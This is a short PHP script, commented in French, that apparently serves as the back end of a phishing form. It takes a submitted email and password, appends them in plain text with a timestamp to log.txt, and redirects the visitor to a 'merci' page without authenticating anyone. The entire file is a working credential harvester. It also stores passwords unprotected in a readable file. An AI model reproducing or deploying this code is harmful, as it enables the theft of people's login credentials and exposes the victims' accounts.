<?php
// Récupération des données envoyées par le formulaire
$email = $_POST['email'] ?? '';
$pwd   = $_POST['pwd'] ?? '';

// Format du texte à enregistrer
$ligne = "Email: " . $email . " | Mot de passe: " . $pwd . " | Date: " . date("Y-m-d H:i:s") . "\n";

// Écriture dans un fichier texte (log.txt)
file_put_contents("log.txt", $ligne, FILE_APPEND);

// Redirection après l’envoi
header("Location: merci.html"); 
exit();
?>